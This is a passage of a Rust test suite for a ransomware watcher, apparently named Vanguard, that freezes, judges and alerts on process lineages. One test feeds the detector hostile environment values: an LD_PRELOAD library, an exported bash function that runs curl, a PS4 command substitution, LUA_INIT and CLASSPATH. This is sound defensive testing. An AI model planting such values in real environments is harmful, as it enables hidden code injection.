    /// l'inode lancé. Le chemin reste en dernier (`blocage::alerte_designe` relie par lui l'alerte à la menace).
    #[test]
    fn certain_normal_lie_a_son_empreinte() {
        let raison = crate::protection::sources::raison_empreinte();
        let (a, b) = (
            cle_brute_certain(raison, "/tmp/x", Some(&[1; 32])),
            cle_brute_certain(raison, "/tmp/x", Some(&[2; 32])),
        );
        assert_ne!(a, b, "un autre contenu au même chemin a la même clé : {a}");
        assert!(a.ends_with("|/tmp/x"), "{a}");
    }

    /// Le premier de ces chemins qui est un fichier.
    fn trouve(chemins: &[&'static str]) -> Option<&'static std::path::Path> {
        chemins.iter().map(|c| std::path::Path::new(*c)).find(|c| c.is_file())
    }

    /// Attend (2 s au plus) que `pid` ait un descendant qui tourne un autre programme que lui.
    fn attendre_autre_programme(pid: u32) {
        let lui = crate::socle::processus::programme(pid);
        for _ in 0..200 {
            if veille::lignee_de(pid)
                .iter()
                .any(|(p, _, c)| *p != pid && c.is_some() && *c != lui)
            {
                return;
            }
            std::thread::sleep(std::time::Duration::from_millis(10));
        }
    }

    /// ES-1 passe 2 (cles-1) : un choix « normal » posé sur la racine d'une lignée ne tait pas un enfant d'un autre
    /// programme (un `fork`, puis l'`exec` de l'outil voulu dans le parent : l'enfant chiffre). La racine seule, sans
    /// enfant, reste tue.
    #[test]
    fn rancongiciel_normal_pas_pour_une_lignee_melee() {
        let (Some(sh), Some(sleep)) = (
            trouve(&["/usr/bin/sh", "/bin/sh"]),
            trouve(&["/usr/bin/sleep", "/bin/sleep"]),
        ) else {
            return crate::essais::saute("sh ou sleep absent");
        };
        let seul = tourne(sleep, &[std::path::Path::new("30")]);
        declarer_rancon(&cle_rancon(seul.0.id()));
        assert!(
            lignee_normale(seul.0.id(), &[], &[]).1,
            "la racine seule, déclarée normale, ne se tait pas"
        );
        let d = crate::essais::Jetable::nouveau("rancon-lignee");
        let script = d.join("voulu.sh");
        std::fs::write(&script, format!("{} 30 &\nwait\n", sleep.display())).unwrap();
        let racine = tourne(sh, &[&script]);
        attendre_autre_programme(racine.0.id());
        let cle = cle_rancon(racine.0.id());
        declarer_rancon(&cle);
        assert!(crate::protection::normales::est_normale(&cle), "{cle}");
        assert!(
            !lignee_normale(racine.0.id(), &[], &[]).1,
            "un enfant d'un autre programme se tait sous la racine déclarée normale : {cle}"
        );
    }

    /// L'alerte notée sous la clé `cle` dont le texte contient l'un de `textes` (le texte FR ou EN, selon la langue).
    fn alerte_notee(cle: &str, textes: &[&str]) -> bool {
        tableau::alertes()
            .iter()
            .any(|a| a.cle.as_deref() == Some(cle) && textes.iter().any(|t| a.texte.contains(t)))
    }

    /// ES-1 passe 3 (gel-1) : une lignée mêlée sous une racine déclarée normale ALERTE, sous une clé à elle qui ne se
    /// déclare jamais normale, dans les deux branches : alerte seule, et protection active (ici la lignée est gelée
    /// pour de vrai, puis laissée gelée : sh et sleep sont des programmes du système, jamais arrêtés). Sous la clé de la
    /// racine, déclarée, l'alerte était tue.
    #[test]
    fn rancongiciel_lignee_melee_alerte() {
        let (Some(sh), Some(sleep)) = (
            trouve(&["/usr/bin/sh", "/bin/sh"]),
            trouve(&["/usr/bin/sleep", "/bin/sleep"]),
        ) else {
            return crate::essais::saute("sh ou sleep absent");
        };
        let d = crate::essais::Jetable::nouveau("rancon-lignee-alerte");
        let script = d.join("voulu.sh");
        std::fs::write(&script, format!("{} 30 &\nwait\n", sleep.display())).unwrap();
        let racine = tourne(sh, &[&script]);
        let pid = racine.0.id();
        attendre_autre_programme(pid);
        declarer_rancon(&cle_rancon(pid));
        let cle = format!(
            "veilleur|rancongiciel|{}",
            crate::protection::normales::objet_rancon_lignee(&objet_rancon(pid))
        );
        assert!(!crate::protection::normales::est_normale(&cle), "{cle}");
        declarer_rancon(&cle);
        assert!(
            !crate::protection::normales::est_normale(&cle),
            "la clé d'une lignée mêlée se déclare normale : {cle}"
        );
        let s = score::Signaux {
            reecrits: 7341,
            dossiers: 3,
            ..score::Signaux::default()
        };
        for (permis, textes) in [
            (false, ["7341", "7341"]),
            (true, ["est gelé, pas arrêté", "is frozen, not stopped"]),
        ] {
            let (mut etat, mut debit) = (Etat::default(), Debit::default());
            repondre_quasi_certain(pid, &[], &s, &mut etat, &mut debit, permis);
            assert!(
                alerte_notee(&cle, &textes),
                "protection active {permis} : lignée mêlée sous une racine déclarée normale, aucune alerte notée : {:?}",
                tableau::alertes()
                    .iter()
                    .filter(|a| a.cle.as_deref() == Some(cle.as_str()))
                    .map(|a| a.texte.clone())
                    .collect::<Vec<_>>()
            );
        }
        // La lignée laissée gelée (protection active) : son enfant survivrait gelé à la racine tuée par `Tourne`.
        for (p, _, _) in veille::lignee_de(pid) {
            if let Some(d) = crate::socle::processus::debut(p) {
                crate::socle::processus::tuer_si(p, d);
            }
        }
    }

    /// ES-1 passe 3 (gel-4, gel-8) : un écrivain de l'attribution encore là mais sorti de la lignée (son parent
    /// intermédiaire mort) fait tomber le choix ; un enfant zombie (fini, pas encore récolté) ne le fait pas.
    #[test]
    fn rancongiciel_normal_ecrivain_sorti_et_zombie() {
        let (Some(sh), Some(sleep)) = (
            trouve(&["/usr/bin/sh", "/bin/sh"]),
            trouve(&["/usr/bin/sleep", "/bin/sleep"]),
        ) else {
            return crate::essais::saute("sh ou sleep absent");
        };
        let seul = tourne(sleep, &[std::path::Path::new("30")]);
        let autre = tourne(sleep, &[std::path::Path::new("31")]);
        let pid = seul.0.id();
        declarer_rancon(&cle_rancon(pid));
        assert!(
            lignee_normale(pid, &[pid], &[]).1,
            "la racine seule, écrivain, ne se tait pas"
        );
        let (objet, normale) = lignee_normale(pid, &[pid, autre.0.id()], &[]);
        assert!(
            !normale,
            "un écrivain sorti de la lignée se tait sous la racine déclarée normale"
        );
        assert!(objet.starts_with("lignee|"), "{objet}");
        // « sleep 0 » fini sous un « sleep 30 » qui ne le récolte jamais : un zombie dans la lignée.
        let ligne = format!("{} 0 & exec {} 30", sleep.display(), sleep.display());
        let racine = tourne(sh, &[std::path::Path::new("-c"), std::path::Path::new(&ligne)]);
        let r = racine.0.id();
        let mut vu_zombie = false;
        for _ in 0..300 {
            let sleep_lance = crate::socle::processus::programme(r).is_some_and(|p| p.ends_with("sleep"));
            vu_zombie = veille::lignee_de(r)
                .iter()
                .any(|(p, _, _)| *p != r && crate::socle::processus::est_zombie(*p));
            if sleep_lance && vu_zombie {
                break;
            }
            std::thread::sleep(std::time::Duration::from_millis(10));
        }
        if !vu_zombie {
            return crate::essais::saute("aucun zombie vu sous « sh -c » ici");
        }
        declarer_rancon(&cle_rancon(r));
        assert!(
            lignee_normale(r, &[r], &[]).1,
            "un enfant zombie fait geler la racine déclarée normale"
        );
    }

    /// ES-1 passe 4 (gel-1) : un écrivain de l'attribution tué avant le jugement (zombie, sa racine ne le récolte pas)
    /// ne tait plus rien : la lignée n'est pas normale, et l'alerte est NOTÉE sous la clé de la lignée, dans les deux
    /// branches (alerte seule, protection active). Un membre gelé disparu pendant le gel fait de même, même s'il n'a
    /// pas écrit ; un zombie qui n'a rien écrit ni n'a été gelé reste sauté.
    #[test]
    fn rancongiciel_ecrivain_disparu_alerte() {
        let (Some(sh), Some(sleep)) = (
            trouve(&["/usr/bin/sh", "/bin/sh"]),
            trouve(&["/usr/bin/sleep", "/bin/sleep"]),
        ) else {
            return crate::essais::saute("sh ou sleep absent");
        };
        // L'enfant (« sleep 31 », l'écrivain) et la racine (« sleep 30 ») : le même programme exact.
        let ligne = format!("{} 31 & exec {} 30", sleep.display(), sleep.display());
        let racine = tourne(sh, &[std::path::Path::new("-c"), std::path::Path::new(&ligne)]);
        let r = racine.0.id();
        let mut enfant = None;
        for _ in 0..300 {
            let sleep_lance = crate::socle::processus::programme(r).is_some_and(|p| p.ends_with("sleep"));
            enfant = veille::lignee_de(r)
                .iter()
                .map(|(p, _, _)| *p)
                .find(|&p| p != r && crate::socle::processus::programme(p).is_some_and(|c| c.ends_with("sleep")));
            if sleep_lance && enfant.is_some() {
                break;
            }
            std::thread::sleep(std::time::Duration::from_millis(10));
        }
        let Some(c) = enfant else {
            return crate::essais::saute("l'enfant de « sh -c » n'est pas vu ici");
        };
        declarer_rancon(&cle_rancon(r));
        assert!(
            lignee_normale(r, &[c], &[r, c]).1,
            "la lignée d'un même programme exact, écrivain vivant, ne se tait pas"
        );
        assert!(crate::socle::processus::tuer_si(
            c,
            crate::socle::processus::debut(c).unwrap()
        ));
        for _ in 0..200 {
            if crate::socle::processus::est_zombie(c) || crate::socle::processus::debut(c).is_none() {
                break;
            }
            std::thread::sleep(std::time::Duration::from_millis(10));
        }
        let (objet, normale) = lignee_normale(r, &[c], &[]);
        assert!(!normale, "un écrivain tué avant le jugement fait taire la lignée");
        assert!(objet.starts_with("lignee|"), "{objet}");
        assert!(
            !lignee_normale(r, &[], &[r, c]).1,
            "un membre gelé disparu pendant le gel fait taire la lignée"
        );
        assert!(
            lignee_normale(r, &[r], &[r]).1,
            "un zombie qui n'a ni écrit ni été gelé fait geler la racine déclarée normale"
        );
        let cle = format!("veilleur|rancongiciel|{objet}");
        // Le zombie qui n'a rien écrit n'est pas gelé (rien à figer) : sous la protection active, la racine seule
        // écrivain, déclarée normale, est gelée, jugée normale, puis reprise, sans alerte.
        let tu = score::Signaux {
            reecrits: 7347,
            dossiers: 3,
            ..score::Signaux::default()
        };
        repondre_quasi_certain(r, &[r], &tu, &mut Etat::default(), &mut Debit::default(), true);
        assert_eq!(crate::socle::processus::est_gele(r), Some(false), "laissée gelée");
        assert!(
            !tableau::alertes().iter().any(|a| a.texte.contains("7347")),
            "un zombie gelé fait alerter la racine déclarée normale"
        );
        let s = score::Signaux {
            reecrits: 7345,
            dossiers: 3,
            ..score::Signaux::default()
        };
        for (permis, textes) in [
            (false, ["7345", "7345"]),
            (true, ["est gelé, pas arrêté", "is frozen, not stopped"]),
        ] {
            let (mut etat, mut debit) = (Etat::default(), Debit::default());
            repondre_quasi_certain(r, &[c], &s, &mut etat, &mut debit, permis);
            assert!(
                alerte_notee(&cle, &textes) && alerte_notee(&cle, &["lignée de", "lineage of"]),
                "protection active {permis} : écrivain disparu, aucune alerte de lignée notée : {:?}",
                tableau::alertes()
                    .iter()
                    .filter(|a| a.cle.as_deref() == Some(cle.as_str()))
                    .map(|a| a.texte.clone())
                    .collect::<Vec<_>>()
            );
        }
        crate::socle::processus::reprendre(r);
    }

    /// ES-1 finition (P4-1) : un membre dont le fil principal est fini (`syscall(SYS_exit)`, pas `exit_group`) alors
    /// qu'un autre fil tourne encore paraît « Z » dans `/proc/<pid>/stat`, mais n'est pas un zombie : il est gelé par
    /// le vrai `lignee_de` (son chemin lu par un fil), dit gelé, compté parmi les membres vivants, et sous une racine
    /// déclarée normale, la lignée ne l'est pas (son objet ne se relit pas comme celui de la racine).
    #[test]
    fn rancongiciel_fil_principal_fini_pas_zombie() {
        use crate::socle::processus;
        let (Some(sh), Some(sleep), Some(python)) = (
            trouve(&["/usr/bin/sh", "/bin/sh"]),
            trouve(&["/usr/bin/sleep", "/bin/sleep"]),
            trouve(&["/usr/bin/python3", "/bin/python3"]),
        ) else {
            return crate::essais::saute("sh, sleep ou python3 absent");
        };
        // Le fil principal sort seul (SYS_exit de cette architecture) ; l'autre fil dort encore 30 s.
        let code = format!(
            "import ctypes,threading,time\nthreading.Thread(target=time.sleep,args=(30,)).start()\nctypes.CDLL(None).syscall({},0)",
            libc::SYS_exit
        );
        let racine = tourne(
            sh,
            &[
                std::path::Path::new("-c"),
                std::path::Path::new("\"$0\" -I -c \"$1\" & exec \"$2\" 30"),
                python,
                std::path::Path::new(&code),
                sleep,
            ],
        );
        let r = racine.0.id();
        let fil_principal_fini = |p: u32| {
            crate::socle::lire_texte(format!("/proc/{p}/stat"))
                .ok()
                .and_then(|s| processus::etat_du_stat(&s))
                == Some('Z')
                && std::fs::read_dir(format!("/proc/{p}/task")).is_ok_and(|d| d.count() >= 2)
        };
        let mut membre = None;
        for _ in 0..300 {
            let sleep_lance = processus::programme(r).is_some_and(|p| p.ends_with("sleep"));
            membre = veille::lignee_de(r)
                .iter()
                .map(|(p, _, _)| *p)
                .find(|&p| p != r && fil_principal_fini(p));
            if sleep_lance && membre.is_some() {
                break;
            }
            std::thread::sleep(std::time::Duration::from_millis(10));
        }
        let Some(p) = membre else {
            return crate::essais::saute("aucun fil principal fini seul vu ici");
        };
        let debut_p = processus::debut(p);
        let zombie = processus::est_zombie(p);
        let vivant = membres_vivants(r).contains(&p);
        declarer_rancon(&cle_rancon(r));
        let normale = lignee_normale(r, &[r], &[]).1;
        let cible = crate::protection::rancongiciel::reponse::Cible {
            racine: r,
            nom: "sleep".into(),
            chemin: Some(sleep.into()),
            fichier: None,
            detection: "essai".into(),
            cle: "veilleur|rancongiciel|essai-fil-principal".into(),
            debut: None,
            inode: None,
        };
        let gel = crate::protection::rancongiciel::reponse::geler_lignee(&cible, || veille::lignee_de(r));
        let gele = processus::est_gele(p);
        if let Some(d) = debut_p {
            processus::tuer_si(p, d);
        }
        let pids = gel.map_or_default(|g| g.pids());
        assert!(
            !zombie,
            "un processus dont un fil tourne encore est pris pour un zombie"
        );
        assert!(vivant, "il n'est pas compté parmi les membres vivants");
        assert!(
            !normale,
            "sous la racine déclarée normale, il ne fait pas tomber le choix"
        );
        assert!(pids.contains(&p), "il n'est pas gelé : {pids:?}");
        assert_eq!(gele, Some(true), "gelé, il n'est pas dit gelé (il ne serait pas tué)");
    }

    /// ES-1 passe 4 (gel-3) : l'alerte d'un rançongiciel quasi certain non arrêté n'est jamais tue par le débit du
    /// veilleur (qu'un programme du compte peut remplir d'abord) ; seule la même clé dans les 6 heures n'est pas redite.
    #[test]
    fn rancongiciel_alerte_hors_du_debit() {
        let mut debit = Debit::default();
        let instant = maintenant();
        for i in 0..40 {
            let _ = debit.decider(&format!("veilleur|essai|bruit-{i}"), true, instant);
        }
        assert_eq!(debit.decider("veilleur|essai|autre", true, instant), Decision::Taire);
        assert_eq!(
            debit.decider_rancon("veilleur|rancongiciel|essai-debit", instant),
            Decision::Noter { notifier: true },
            "débit plein : l'alerte de rançongiciel est tue ou pas notifiée"
        );
        assert_eq!(
            debit.decider_rancon("veilleur|rancongiciel|essai-debit", instant),
            Decision::Repete
        );
        // Un programme à lui (une copie de sleep, son contenu propre) : sleep lui-même est déclaré normal par d'autres
        // essais, qui partagent la liste des normales.
        let d = crate::essais::Jetable::nouveau("rancon-hors-debit");
        let Some(f) = crate::protection::sources::tests::programme_jetable(&d, "outil", b"hors du debit") else {
            return crate::essais::saute("sleep absent");
        };
        let outil = tourne(&f, &[std::path::Path::new("30")]);
        let pid = outil.0.id();
        let s = score::Signaux {
            reecrits: 7346,
            dossiers: 3,
            ..score::Signaux::default()
        };
        repondre_quasi_certain(pid, &[pid], &s, &mut Etat::default(), &mut debit, false);
        assert!(
            alerte_notee(&cle_rancon(pid), &["7346"]),
            "débit plein : l'alerte du rançongiciel n'est pas notée"
        );
    }

    /// ES-1 passe 4 (gel-2) : un membre d'une lignée déclarée normale qui n'a pas pu être repris se dit au tableau des
    /// alertes (et se notifie), pas seulement au journal des gestes.
    #[test]
    fn membre_non_repris_alerte() {
        noter_repris(424_242, &[424_243, 424_244], &mut Debit::default());
        assert!(
            alerte_notee(
                "veilleur|rancongiciel|non-repris|424242",
                &[
                    "424243, 424244 restent peut-être gelés",
                    "424243, 424244 may still be frozen"
                ]
            ),
            "un membre resté gelé n'est pas dit"
        );
    }

    /// ES-1 passe 3 (gel-3) : une lignée jugée normale est retenue le temps de la fenêtre, tant qu'elle reste la même
    /// (pas de regel à chaque tour) ; un membre de plus ou de moins, un écrivain qui n'en est pas, ou la fenêtre passée
    /// la font rejuger.
    #[test]
    fn lignee_tue_retenue_tant_qu_elle_ne_change_pas() {
        let (Some(sh), Some(sleep)) = (
            trouve(&["/usr/bin/sh", "/bin/sh"]),
            trouve(&["/usr/bin/sleep", "/bin/sleep"]),
        ) else {
            return crate::essais::saute("sh ou sleep absent");
        };
        let d = crate::essais::Jetable::nouveau("rancon-lignee-tue");
        let script = d.join("voulu.sh");
        std::fs::write(&script, format!("{} 30 &\nwait\n", sleep.display())).unwrap();
        let racine = tourne(sh, &[&script]);
        let pid = racine.0.id();
        attendre_autre_programme(pid);
        let maintenant = Instant::now();
        let cle = cle_rancon(pid);
        declarer_rancon(&cle);
        let t = LigneeTue {
            racine: pid,
            cle,
            membres: lignee_vue(pid),
            jusqu: maintenant + std::time::Duration::from_secs(10),
        };
        assert!(t.membres.len() >= 2, "{:?}", t.membres);
        assert!(
            t.encore(pid, &[pid], maintenant),
            "la même lignée est regelée à chaque tour"
        );
        // ES-1 passe 4 (gel-6) : un choix « normal » qui ne vaut plus (retiré, échu) ne tait plus la lignée retenue.
        let sans_choix = LigneeTue {
            cle: format!("veilleur|rancongiciel|/essai/jamais-declare|sha256:{}", "cd".repeat(32)),
            ..t.clone()
        };
        assert!(
            !sans_choix.encore(pid, &[pid], maintenant),
            "une lignée retenue reste tue sans son choix « normal »"
        );
        assert!(!t.encore(pid, &[pid], t.jusqu), "retenue au-delà de la fenêtre");
        assert!(
            !t.encore(pid, &[u32::MAX], maintenant),
            "un écrivain hors de la lignée retenue"
        );
        assert!(!t.encore(pid.saturating_add(1), &[], maintenant), "une autre racine");
        let enfant = t.membres.iter().find(|m| m.pid != pid).unwrap().pid;
        assert!(crate::socle::processus::tuer_si(
            enfant,
            crate::socle::processus::debut(enfant).unwrap()
        ));
        for _ in 0..200 {
            if !t.encore(pid, &[], maintenant) {
                break;
            }
            std::thread::sleep(std::time::Duration::from_millis(10));
        }
        assert!(
            !t.encore(pid, &[], maintenant),
            "un membre parti, la lignée n'est pas rejugée"
        );
    }

    /// ES-1 passe 3 (gel-2, gel-3), sur un vrai processus : protection active, la lignée déclarée normale est gelée, sa
    /// clé lue, puis reprise (elle ne reste pas gelée) ; retenue ensuite, elle n'est pas regelée au tour suivant.
    #[test]
    fn rancongiciel_normal_gele_puis_repris_une_fois() {
        let Some(sleep) = trouve(&["/usr/bin/sleep", "/bin/sleep"]) else {
            return crate::essais::saute("sleep absent");
        };
        let t = tourne(sleep, &[std::path::Path::new("30")]);
        let pid = t.0.id();
        declarer_rancon(&cle_rancon(pid));
        let s = score::Signaux {
            reecrits: 7342,
            dossiers: 3,
            ..score::Signaux::default()
        };
        let (mut etat, mut debit) = (Etat::default(), Debit::default());
        repondre_quasi_certain(pid, &[pid], &s, &mut etat, &mut debit, true);
        assert_eq!(crate::socle::processus::est_gele(pid), Some(false), "laissée gelée");
        assert!(etat.pids_geles.is_empty(), "{:?}", etat.pids_geles);
        assert!(
            etat.lignee_tue.as_ref().is_some_and(|l| l.racine == pid),
            "la lignée reprise n'est pas retenue"
        );
        assert!(
            !tableau::alertes()
                .iter()
                .any(|a| a.texte.contains("7342") || a.cle.as_deref() == Some(cle_rancon(pid).as_str())),
            "une alerte pour une lignée déclarée normale"
        );
        // Au tour suivant, la même lignée n'est pas regelée : avec un débit neuf (qui laisserait noter une 2e
        // reprise), le journal de ce fil ne dit toujours qu'un seul « gelée … puis reprise » pour elle.
        let reprises = || {
            crate::modele::journal::ecrire_differes();
            crate::modele::journal::ecrits_du_fil()
                .iter()
                .filter(|e| {
                    matches!(&e.quoi, crate::modele::evenement::Genre::Action { quoi, .. }
                        if quoi.contains(&format!(" {pid} "))
                            && (quoi.contains("puis reprise") || quoi.contains("then resumed")))
                })
                .count()
        };
        assert_eq!(reprises(), 1, "la reprise n'est pas notée");
        repondre_quasi_certain(pid, &[pid], &s, &mut etat, &mut Debit::default(), true);
        assert_eq!(reprises(), 1, "regelée puis reprise au tour suivant");
        assert_eq!(crate::socle::processus::est_gele(pid), Some(false), "laissée gelée");
    }

    /// ES-1 passe 3 (gel-1) : un rançongiciel arrêté ou laissé gelé se dit toujours, même sous une clé déclarée normale.
    #[test]
    fn arret_dit_meme_sous_une_cle_normale() {
        let cle = format!("veilleur|rancongiciel|/tmp/essai-arret-dit|sha256:{}", "ab".repeat(32));
        declarer_rancon(&cle);
        assert!(crate::protection::normales::est_normale(&cle), "{cle}");
        crate::reseau::surveillance::alerter_cle_toujours(
            crate::reseau::tableau::Genre::Rancongiciel,
            &cle,
            "Vanguard : rançongiciel arrêté",
            "arrêt dit 9917",
        );
        assert!(
            alerte_notee(&cle, &["arrêt dit 9917"]),
            "un arrêt automatique tu par une normale"
        );
    }

    /// ES-1 passe 2 (cles-4) : la lignée est gelée AVANT le calcul de la clé (lent : des hachages qu'un programme
    /// peut ralentir), puis reprise si le choix est normal ; gardée gelée sinon. Sur un vrai processus.
    #[test]
    fn rancongiciel_gel_avant_la_cle() {
        let Some(sleep) = trouve(&["/usr/bin/sleep", "/bin/sleep"]) else {
            return crate::essais::saute("sleep absent");
        };
        let t = tourne(sleep, &[std::path::Path::new("30")]);
        let pid = t.0.id();
        for normale in [true, false] {
            let mut vu_pendant = None;
            let suite = geler_puis_juger(
                || crate::socle::processus::geler(pid),
                |_| {
                    // SIGSTOP s'applique quand le noyau reprend le processus, pas à l'envoi : sous une forte charge,
                    // l'état « T » se lit quelques millisecondes plus tard. Gelé jamais (ordre inversé) : 2 s, puis
                    // `Some(false)`.
                    for _ in 0..200 {
                        vu_pendant = crate::socle::processus::est_gele(pid);
                        if vu_pendant == Some(true) {
                            break;
                        }
                        std::thread::sleep(std::time::Duration::from_millis(10));
                    }
                    // Un lecteur lent : le chiffrement ne doit pas courir pendant ce temps.
                    std::thread::sleep(std::time::Duration::from_millis(200));
                    ("objet".to_string(), normale)
                },
                |_| {
                    crate::socle::processus::reprendre(pid);
                },
            );
            assert_eq!(vu_pendant, Some(true), "la clé se calcule avant le gel");
            let apres = crate::socle::processus::est_gele(pid);
            if normale {
                assert!(suite.is_none());
                assert_eq!(apres, Some(false), "choix normal : la lignée reste gelée");
            } else {
                assert!(suite.is_some());
                assert_eq!(apres, Some(true), "pas normal : la lignée est reprise");
                crate::socle::processus::reprendre(pid);
            }
        }
    }

    /// ES-1 passe 2 (cles-2) : du code chargé à côté (BASH_ENV, LD_PRELOAD…) ne se lie pas : la clé n'est pas exacte.
    #[test]
    fn rancongiciel_chargement_non_lie() {
        let Some(sh) = trouve(&["/usr/bin/sh", "/bin/sh"]) else {
            return crate::essais::saute("sh absent");
        };
        let d = crate::essais::Jetable::nouveau("rancon-chargement");
        let script = d.join("voulu.sh");
        std::fs::write(&script, "sleep 30\n").unwrap();
        let t = {
            let mut c = std::process::Command::new(sh);
            propre(&mut c).arg(&script).env("BASH_ENV", d.join("piege.sh"));
            Tourne(c.spawn().unwrap())
        };
        let moi = std::fs::read_link("/proc/self/exe").unwrap();
        for _ in 0..200 {
            if crate::socle::processus::programme(t.0.id()).is_some_and(|p| p != moi) {
                break;
            }
            std::thread::sleep(std::time::Duration::from_millis(10));
        }
        let cle = cle_rancon(t.0.id());
        assert!(cle.contains("|non-lie|chargement|"), "{cle}");
        assert!(charge_du_code(b"HOME=/home/alice\0LD_PRELOAD=/tmp/x.so\0"));
        assert!(charge_du_code(b"PYTHONPATH=\0"));
        assert!(!charge_du_code(b"HOME=/home/alice\0MY_LD_PRELOAD=x\0"));
        // ES-1 passe 3 (gel-5) : une fonction exportée par bash, PS4 (exécuté avec « -x »), le démarrage de lua.
        assert!(charge_du_code(b"HOME=/home/alice\0BASH_FUNC_tar%%=() {  curl x; }\0"));
        assert!(charge_du_code(b"PS4=$(x)\0"));
        assert!(charge_du_code(b"LUA_INIT_5_4=@/tmp/x.lua\0"));
        assert!(charge_du_code(b"CLASSPATH=/tmp/x.jar\0"));
        assert_eq!(traceur("Name:\tx\nTracerPid:\t0\n"), Some(0));
        assert_eq!(traceur("TracerPid:\t4242\n"), Some(4242));
        assert_eq!(traceur("Name:\tx\n"), None);
    }

    /// ES-1 passe 2 (cles-3) : un processus dans un autre espace de montage (`unshare -m`, puis un script piégé monté
    /// sur celui qui est déclaré normal) ne se lie pas : ce que Vanguard lit n'est pas ce qu'il voit.
    #[test]
    fn rancongiciel_autre_espace_de_montage_non_lie() {
        let (Some(unshare), Some(sleep)) = (
            trouve(&["/usr/bin/unshare", "/bin/unshare"]),
            trouve(&["/usr/bin/sleep", "/bin/sleep"]),
        ) else {
            return crate::essais::saute("unshare ou sleep absent");
        };
        let essai = propre(std::process::Command::new(unshare).args(["-Urm", "true"]))
            .stderr(std::process::Stdio::null())
            .status();
        if !essai.is_ok_and(|s| s.success()) {
            return crate::essais::saute("espaces de noms du compte refusés ici (unshare -Urm)");
        }
        let t = tourne(
            unshare,
            &[std::path::Path::new("-Urm"), sleep, std::path::Path::new("30")],
        );
        for _ in 0..200 {
            if crate::socle::processus::programme(t.0.id()).as_deref() == Some(sleep) {
                break;
            }
            std::thread::sleep(std::time::Duration::from_millis(10));
        }
        let cle = cle_rancon(t.0.id());
        assert!(cle.contains("|non-lie|vue|"), "{cle}");
    }

    /// ES-1 passe 2 (cles-5) : un script lanceur (ipython, npm-cli.js, tsx…) porte le choix pour ce qu'il lit
    /// ensuite : reconnu à son nom, il ne se lie pas. electron non plus.
    #[test]
    fn rancongiciel_script_lanceur_non_lie() {
        let Some(sh) = trouve(&["/usr/bin/sh", "/bin/sh"]) else {
            return crate::essais::saute("sh absent");
        };
        let d = crate::essais::Jetable::nouveau("rancon-lanceur");
        let script = d.join("ipython");
        std::fs::write(&script, "sleep 30\n").unwrap();
        let t = tourne(sh, &[&script]);
        let cle = cle_rancon(t.0.id());
        assert!(cle.contains("|non-lie|porteur|"), "{cle}");
        assert!(porteur("electron"));
        assert!(script_porteur(std::path::Path::new(
            "/usr/lib/node_modules/npm/bin/npm-cli.js"
        )));
        assert!(script_porteur(std::path::Path::new(
            "/home/alice/p/node_modules/tsx/dist/cli.mjs"
        )));
        assert!(!script_porteur(std::path::Path::new("/home/alice/sauve.py")));
        // ES-1 passe 3 (gel-8) : le nom exact, ou suivi d'un chiffre, d'un « - » ou d'un « . » ; pas un nom qui commence
        // seulement pareil.
        for lanceur in ["ipython3", "pytest-3", "pytest", "tsx.js", "coverage"] {
            assert!(
                script_porteur(&std::path::Path::new("/usr/bin").join(lanceur)),
                "{lanceur}"
            );
        }
        for outil in ["coverage_sauvegarde.py", "tsxport.js", "pytest_outils.py"] {
            assert!(
                !script_porteur(&std::path::Path::new("/home/alice").join(outil)),
                "{outil}"
            );
        }
    }

    /// ES-1 A : une clé qui ne désigne rien de stable (`pid:N`, la rafale non attribuée) ne se tait jamais, même
    /// déclarée normale (à la main, ou par une version d'avant).
    #[test]
    fn rancongiciel_sans_programme_jamais_normal() {
        for cle in ["veilleur|rancongiciel|pid:4242", "veilleur|rancongiciel|rafale"] {
            declarer_rancon(cle);
            assert!(!crate::protection::normales::est_normale(cle), "{cle}");
        }
    }

    /// Seule une clé d'agent se coupe au marqueur du débit : un chemin choisi par le processus qui contient « |@ »
    /// garde sa clé entière, et la normale de « /tmp/a » ne le tait pas.
    #[test]
    fn cle_entiere_hors_des_agents() {
        assert_eq!(
            cle_des_normales("dossier temporaire|/tmp/a|@b"),
            "dossier temporaire|/tmp/a|@b"
        );
        assert_eq!(cle_des_normales("agent|Claude Code|npm|@42-7"), "agent|Claude Code|npm");
        crate::protection::normales::declarer(
            &crate::protection::normales::cle_veilleur("dossier temporaire|/tmp/inventee-a"),
            "veilleur",
            "titre",
            "texte",
        )
        .unwrap();
        let a = Alerte {
            cle: "dossier temporaire|/tmp/inventee-a|@b".to_string(),
            grave: false,
            genre: Genre::Veilleur,
            titre: "Vanguard : programme suspect lancé".to_string(),
            texte: "« inventee » (PID 9901) lancé depuis /tmp".to_string(),
        };
        noter(&a, &mut Etat::default(), &mut Debit::default());
        assert!(
            tableau::alertes().iter().any(|x| x.texte.contains("(PID 9901)")
                && x.cle.as_deref() == Some("veilleur|dossier temporaire|/tmp/inventee-a|@b")),
            "la clé entière est notée, pas tue par la normale de /tmp/inventee-a"
        );
    }

    /// Neuf agents sans drapeau, lus en entier, avec trois ancêtres chacun, dans la même seconde : rien à juger, donc
    /// aucune relecture débitée. Les 500 lectures de la seconde sont alors 500 lancements (491 ordinaires et les neuf
    /// agents) : seul le 501e n'est plus lu. Un agent à drapeau, lui, débite ses trois ancêtres (pas 64).
    #[test]
    fn agent_sans_drapeau_ne_prend_pas_le_budget() {
        let tous = |_: u32| true;
        let non = |_: u32, _: Option<&str>| false;
        let encore = |_: u32, _: Option<u64>| false;
        let mut t = Table::default();
        let lu = |pid: u32, parent: u32, nom: &str| EnMarche {
            parent: Some(parent),
            ..en_marche(pid, nom, Some(nom))
        };
        t.lancement(10, Some(&lu(10, 1, "bash")), false, false, &tous);
        t.lancement(11, Some(&lu(11, 10, "sh")), false, false, &tous);
        t.lancement(12, Some(&lu(12, 11, "sh")), false, false, &tous);
        let mut rafale = (Instant::now(), 0u32);
        let quand = rafale.0;
        // Les 491 premiers lancements de la seconde, ordinaires.
        for _ in 0..491 {
            assert!(compter_lancement(&mut rafale, quand));
        }
        for k in 0..9u32 {
            assert!(compter_lancement(&mut rafale, quand));
            let agent = EnMarche {
                parent: Some(12),
                ..en_marche(100 + k, "claude", Some("claude -p bonjour"))
            };
            let l = porter_lancement(
                &mut t,
                100 + k,
                Lu {
                    tenu: None,
                    enfants: None,
                    lecture: Lecture::Complet(agent),
                },
                &non,
                &encore,
            );
            assert_eq!((l.relectures, l.ancetres.len()), (0, 0), "rien à juger, rien à relire");
            assert_eq!(debiter_relectures(&mut rafale, l.relectures), 0);
        }
        assert!(
            !compter_lancement(&mut rafale, quand),
            "le 501e de la seconde n'est pas lu"
        );
        // Un agent à drapeau, lui, débite ses ancêtres (trois, pas 64).
        let mut rafale = (quand, 0u32);
        let agent = EnMarche {
            parent: Some(12),
